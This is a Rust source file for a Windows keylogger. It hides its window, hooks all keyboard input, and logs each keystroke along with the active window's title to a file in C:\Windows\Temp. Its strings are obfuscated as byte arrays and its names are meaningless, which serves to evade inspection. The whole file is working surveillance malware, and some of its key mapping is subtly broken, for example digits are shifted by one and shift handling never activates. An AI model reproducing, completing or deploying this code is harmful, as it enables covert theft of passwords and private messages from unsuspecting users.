```rust
#![windows_subsystem = "windows"]
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::shared::minwindef::{LPARAM,LRESULT,WPARAM};
use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::um::winuser::{
    CallNextHookEx,DispatchMessageW,GetForegroundWindow,GetKeyState,
    GetMessageW,GetWindowTextW,TranslateMessage,UnhookWindowsHookEx,
    HC_ACTION,KBDLLHOOKSTRUCT,VK_ADD,VK_BACK,VK_CANCEL,VK_CAPITAL,
    VK_CLEAR,VK_CONTROL,VK_DECIMAL,VK_DELETE,VK_DIVIDE,VK_DOWN,
    VK_END,VK_ESCAPE,VK_HELP,VK_HOME,VK_INSERT,VK_LCONTROL,
    VK_LEFT,VK_LSHIFT,VK_LWIN,VK_MENU,VK_MULTIPLY,VK_NEXT,
    VK_NUMLOCK,VK_NUMPAD0,VK_NUMPAD1,VK_NUMPAD2,VK_NUMPAD3,
    VK_NUMPAD4,VK_NUMPAD5,VK_NUMPAD6,VK_NUMPAD7,VK_NUMPAD8,
    VK_NUMPAD9,VK_OEM_1,VK_OEM_2,VK_OEM_3,VK_OEM_4,VK_OEM_5,
    VK_OEM_6,VK_OEM_7,VK_OEM_CLEAR,VK_OEM_COMMA,VK_OEM_MINUS,
    VK_OEM_PERIOD,VK_OEM_PLUS,VK_PAUSE,VK_PLAY,VK_PRINT,
    VK_PRIOR,VK_RCONTROL,VK_RETURN,VK_RIGHT,VK_RSHIFT,
    VK_RWIN,VK_SCROLL,VK_SELECT,VK_SEPARATOR,VK_SHIFT,
    VK_SLEEP,VK_SNAPSHOT,VK_SPACE,VK_SUBTRACT,VK_TAB,
    VK_UP,VK_ZOOM,WM_KEYDOWN,WM_KEYUP,WM_SYSKEYDOWN
};
static mut a1:bool=false;
static mut a2:*mut winapi::shared::windef::HWND__=std::ptr::null_mut();
static mut a3:winapi::shared::windef::HHOOK=std::ptr::null_mut();
unsafe extern "system" fn b1(c:i32,d:WPARAM,e:LPARAM)->LRESULT{
    if c==HC_ACTION{
        let f=&*(e as*const KBDLLHOOKSTRUCT);
        if d==WM_KEYDOWN as usize||d==WM_SYSKEYDOWN as usize{
            let g=(GetKeyState(VK_CAPITAL)&0x0001)!=0;
            let h=GetForegroundWindow();
            if h!=a2{
                a2=h;
                let mut i=vec![0u16;256];
                GetWindowTextW(h,i.as_mut_ptr(),256);
                let j=String::from_utf16_lossy(&i);
                let k=[91,87,105,110,100,111,119,58,32];
                let l=[93,10];
                let m=k.iter().cloned()
                    .chain(j.trim_end_matches('\0').encode_utf16())
                    .chain(l.iter().cloned()).collect::<Vec<_>>();
                b2(&String::from_utf16_lossy(&m));
            }
            let o=match f.vkCode as i32{
                0x41=>if g{if a1{"A"}else{"a"}}else{if a1{"A"}else{"a"}},
                0x42=>if g{if a1{"B"}else{"b"}}else{if a1{"B"}else{"b"}},
                0x43=>if g{if a1{"c"}else{"C"}}else{if a1{"C"}else{"c"}},
                0x44=>if g{if a1{"d"}else{"D"}}else{if a1{"D"}else{"d"}},
                0x45=>if g{if a1{"e"}else{"E"}}else{if a1{"E"}else{"e"}},
                0x46=>if g{if a1{"f"}else{"F"}}else{if a1{"F"}else{"f"}},
                0x47=>if g{if a1{"g"}else{"G"}}else{if a1{"G"}else{"g"}},
                0x48=>if g{if a1{"h"}else{"H"}}else{if a1{"H"}else{"h"}},
                0x49=>if g{if a1{"i"}else{"I"}}else{if a1{"I"}else{"i"}},
                0x4A=>if g{if a1{"j"}else{"J"}}else{if a1{"J"}else{"j"}},
                0x4B=>if g{if a1{"k"}else{"K"}}else{if a1{"K"}else{"k"}},
                0x4C=>if g{if a1{"l"}else{"L"}}else{if a1{"L"}else{"l"}},
                0x4D=>if g{if a1{"m"}else{"M"}}else{if a1{"M"}else{"m"}},
                0x4E=>if g{if a1{"n"}else{"N"}}else{if a1{"N"}else{"n"}},
                0x4F=>if g{if a1{"o"}else{"O"}}else{if a1{"O"}else{"o"}},
                0x50=>if g{if a1{"p"}else{"P"}}else{if a1{"P"}else{"p"}},
                0x51=>if g{if a1{"q"}else{"Q"}}else{if a1{"Q"}else{"q"}},
                0x52=>if g{if a1{"r"}else{"R"}}else{if a1{"R"}else{"r"}},
                0x53=>if g{if a1{"s"}else{"S"}}else{if a1{"S"}else{"s"}},
                0x54=>if g{if a1{"t"}else{"T"}}else{if a1{"T"}else{"t"}},
                0x55=>if g{if a1{"u"}else{"U"}}else{if a1{"U"}else{"u"}},
                0x56=>if g{if a1{"v"}else{"V"}}else{if a1{"V"}else{"v"}},
                0x57=>if g{if a1{"w"}else{"W"}}else{if a1{"W"}else{"w"}},
                0x58=>if g{if a1{"x"}else{"X"}}else{if a1{"X"}else{"x"}},
                0x59=>if g{if a1{"y"}else{"Y"}}else{if a1{"Y"}else{"y"}},
                0x5A=>if g{if a1{"z"}else{"Z"}}else{if a1{"Z"}else{"z"}},
                VK_SLEEP=>"[SLEEP]",
                VK_NUMPAD0=>"0",VK_NUMPAD1=>"1",VK_NUMPAD2=>"2",
                VK_NUMPAD3=>"3",VK_NUMPAD4=>"4",VK_NUMPAD5=>"5",
                VK_NUMPAD6=>"6",VK_NUMPAD7=>"7",VK_NUMPAD8=>"8",
                VK_NUMPAD9=>"9",VK_MULTIPLY=>"*",VK_ADD=>"+",
                VK_SEPARATOR=>"-",VK_SUBTRACT=>"-",VK_DECIMAL=>".",
                VK_DIVIDE=>"/",
                0x70=>"[F1]",0x71=>"[F2]",0x72=>"[F3]",
                0x73=>"[F4]",0x74=>"[F5]",0x75=>"[F6]",
                0x76=>"[F7]",0x77=>"[F8]",0x78=>"[F9]",
                0x79=>"[F10]",0x7A=>"[F11]",0x7B=>"[F12]",
                0x7C=>"[F13]",0x7D=>"[F14]",0x7E=>"[F15]",
                0x7F=>"[F16]",0x80=>"[F17]",0x81=>"[F18]",
                0x82=>"[F19]",0x83=>"[F20]",0x84=>"[F21]",
                0x85=>"[F22]",0x86=>"[F23]",0x87=>"[F24]",
                VK_NUMLOCK=>"[NUM-LOCK]",VK_SCROLL=>"[SCROLL-LOCK]",
                VK_BACK=>"[BACK]",VK_TAB=>"[TAB]",VK_CLEAR=>"[CLEAR]",
                VK_RETURN=>"[ENTER]",VK_SHIFT=>"[SHIFT]",
                VK_CONTROL=>"[CTRL]",VK_MENU=>"[ALT]",
                VK_PAUSE=>"[PAUSE]",VK_CAPITAL=>"[CAP-LOCK]",
                VK_ESCAPE=>"[ESC]",VK_SPACE=>"[SPACE]",
                VK_PRIOR=>"[PAGEUP]",VK_NEXT=>"[PAGEDOWN]",
                VK_END=>"[END]",VK_HOME=>"[HOME]",VK_LEFT=>"[LEFT]",
                VK_UP=>"[UP]",VK_RIGHT=>"[RIGHT]",VK_DOWN=>"[DOWN]",
                VK_SELECT=>"[SELECT]",VK_PRINT=>"[PRINT]",
                VK_SNAPSHOT=>"[PRTSCRN]",VK_INSERT=>"[INS]",
                VK_DELETE=>"[DEL]",VK_HELP=>"[HELP]",
                0x30=>if a1{"!"}else{"1"},0x31=>if a1{"@"}else{"2"},
                0x32=>if a1{"#"}else{"3"},0x33=>if a1{"$"}else{"4"},
                0x34=>if a1{"%"}else{"5"},0x35=>if a1{"^"}else{"6"},
                0x36=>if a1{"&"}else{"7"},0x37=>if a1{"*"}else{"8"},
                0x38=>if a1{"("}else{"9"},0x39=>if a1{")"}else{"0"},
                VK_LWIN=>"[WIN]",VK_RWIN=>"[WIN]",
                VK_LSHIFT=>"[SHIFT]",VK_RSHIFT=>"[SHIFT]",
                VK_LCONTROL=>"[CTRL]",VK_RCONTROL=>"[CTRL]",
                VK_OEM_1=>if a1{":"}else{";"},
                VK_OEM_PLUS=>if a1{"+"}else{"="},
                VK_OEM_COMMA=>if a1{"<"}else{","},
                VK_OEM_MINUS=>if a1{"_"}else{"-"},
                VK_OEM_PERIOD=>if a1{">"}else{"."},
                VK_OEM_2=>if a1{"?"}else{"/"},
                VK_OEM_3=>if a1{"~"}else{"`"},
                VK_OEM_4=>if a1{"{"}else{"["},
                VK_OEM_5=>if a1{"\\"}else{"|"},
                VK_OEM_6=>if a1{"}"}else{"]"},
                VK_OEM_7=>if a1{"\""}else{"'"},
                VK_PLAY=>"[PLAY]",VK_ZOOM=>"[ZOOM]",
                VK_OEM_CLEAR=>"[CLEAR]",VK_CANCEL=>"[CTRL-C]",
                _=>"[UNKNOWN]",
            };
            b2(o);
        }
        if d==WM_KEYUP as usize&&(f.vkCode==VK_LSHIFT as u32||f.vkCode==VK_RSHIFT as u32){
            a1=false;
        }
    }
    CallNextHookEx(a3,c,d,e)
}
fn b2(p:&str){
    let q=[67,58,92,87,105,110,100,111,119,115,92,84,101,109,112,92,108,111,103,46,116,120,116];
    let r=q.iter().map(|&s|s as u8 as char).collect::<String>();
    if let Ok(mut t)=OpenOptions::new().create(true).append(true).open(r){
        let _=writeln!(t,"{}",p);
    }
}
unsafe fn b3(){
    UnhookWindowsHookEx(a3);
}
fn main(){
    unsafe{
        let u=[42,93,32,76,111,103,103,101,114,32,115,116,97,114,116,101,100];
        let v=u.iter().map(|&w|w as u8 as char).collect::<String>();
        println!("{}",v);
        let x=GetModuleHandleW(null_mut());
        if x.is_null(){
            let y=[70,97,105,108,101,100,32,116,111,32,103,101,116,32,109,111,100,117,108,101,32,104,97,110,100,108,101];
            let z=y.iter().map(|&a0|a0 as u8 as char).collect::<String>();
            println!("{}",z);
            return;
        }
        a3=winapi::um::winuser::SetWindowsHookExW(
            winapi::um::winuser::WH_KEYBOARD_LL,
            Some(b1),
            x,
            0,
        );
        if a3.is_null(){
            let aa=[70,97,105,108,101,100,32,116,111,32,115,101,116,32,104,111,111,107];
            let ab=aa.iter().map(|&ac|ac as u8 as char).collect::<String>();
            println!("{}",ab);
            return;
        }
        let ad=[42,93,32,75,101,121,67,97,112,116,117,114,101,32,115,116,97,114,116,101,100,32,104,97,110,100,108,101,114,32,115,101,116];
        let ae=ad.iter().map(|&af|af as u8 as char).collect::<String>();
        println!("{}",ae);
        let mut ag=std::mem::zeroed();
        while GetMessageW(&mut ag,null_mut(),0,0)>0{
            TranslateMessage(&ag);
            DispatchMessageW(&ag);
        }
        b3();
    }
}
```